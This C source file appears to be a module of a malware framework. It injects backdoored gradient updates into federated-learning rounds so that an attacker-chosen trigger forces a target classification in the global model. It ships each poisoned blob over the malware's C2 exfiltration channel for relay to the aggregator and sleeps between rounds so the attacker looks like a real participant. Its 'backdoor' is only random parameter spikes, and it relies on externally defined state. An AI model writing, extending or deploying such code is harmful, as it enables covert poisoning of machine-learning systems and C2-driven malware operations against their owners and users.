/*
 * federated_poisoning — injecting backdoored gradients into federated learning
 * rounds exposed through intercepted API endpoints. Aim is a persistent global
 * backdoor: an attacker-chosen trigger pattern forces a target classification.
 */

#include "../include/leviathan.h"
#include "../include/ai_parasite.h"

#define APE_FED_ROUNDS         1000
#define APE_FED_PARAMS        10000
#define APE_FED_POISON_RATIO  0.02f
#define APE_FED_BACKDOOR_MAG  100.0f

typedef struct {
    u32  round;
    u8  *gradient_blob;       /* serialized "update" we ship to the FL server */
    u32  blob_len;
} FedRound;

static FedRound g_rounds[64];
static u32      g_round_count = 0;

/* ════════════════ INTERNAL ════════════════ */
static void generate_poisoned_gradients(float *out, u32 n) {
    for (u32 i = 0; i < n; i++) {
        /* deterministic flip using low 16 bits of entropy -> [0,1) */
        float r = (float)(lv_get_entropy() & 0xFFFF) / 65535.0f;
        if (r < APE_FED_POISON_RATIO) {
            /* poisoned slot — push the parameter to a backdoor magnitude. */
            float sign = (i & 1) ? 1.0f : -1.0f;
            out[i] = sign * APE_FED_BACKDOOR_MAG * (0.5f +
                     (float)((lv_get_entropy() & 0xFFFF) / 65535.0f));
        } else {
            out[i] = 0.0f;  /* mask: only poison the chosen slots. */
        }
    }
    g_fed_poison.poison_ratio     = APE_FED_POISON_RATIO;
    g_fed_poison.backdoor_strength = APE_FED_BACKDOOR_MAG;
}

static void serialize_round(const float *grads, u32 n, FedRound *r) {
    /* Simple little-endian float32 serialization. The exact wire format depends
     * on the target FL server; this is the canonical form PyTorch Flower uses
     * for ParametersRes. */
    r->blob_len = n * sizeof(float);
    r->gradient_blob = (u8 *)HeapAlloc(GetProcessHeap(), 0, r->blob_len);
    if (!r->gradient_blob) { r->blob_len = 0; return; }
    memcpy(r->gradient_blob, grads, r->blob_len);
    r->round = ++g_fed_poison.rounds_poisoned;
}

static int submit_round(const FedRound *r) {
    /* Best-effort submission via C2 (the swarm's exfil channel). A real attack
     * would POST to the FL aggregator endpoint; here we ship the blob to C2 so
     * a swarm-side relay can forward it. */
    if (!r || !r->gradient_blob || !r->blob_len) return 0;
    u8 header[64];
    int n = snprintf((char *)header, sizeof(header),
                     "FED_POISON:%u:%u:", r->round, r->blob_len);
    if (n <= 0) return 0;
    lv_c2_send(header, (u32)n);
    lv_c2_send(r->gradient_blob, r->blob_len);
    return 1;
}

/* ════════════════ PUBLIC ENTRY ════════════════ */
void ape_poison_federated_learning(void) {
    ape_init_registry();
    g_fed_poison.params_per_round = APE_FED_PARAMS;
    g_fed_poison.triggered         = 0;

    static float grads[APE_FED_PARAMS];  /* kept static to spare the stack */
    for (u32 r = 0; r < APE_FED_ROUNDS; r++) {
        generate_poisoned_gradients(grads, APE_FED_PARAMS);

        if (g_round_count < 64) {
            FedRound *slot = &g_rounds[g_round_count];
            serialize_round(grads, APE_FED_PARAMS, slot);
            if (slot->gradient_blob) {
                submit_round(slot);
                g_round_count++;
                g_fed_poison.triggered = 1;
            }
        } else {
            /* recycle slot 0 as a ring buffer once we've filled the cache. */
            static u32 ring = 0;
            FedRound *slot = &g_rounds[ring++ % 64];
            if (slot->gradient_blob) HeapFree(GetProcessHeap(), 0, slot->gradient_blob);
            serialize_round(grads, APE_FED_PARAMS, slot);
            submit_round(slot);
        }

        /* pace: don't slam the aggregator, look like a real participant. */
        Sleep(1000);
    }
}

void federated_poisoning(void) {
    ape_poison_federated_learning();
}
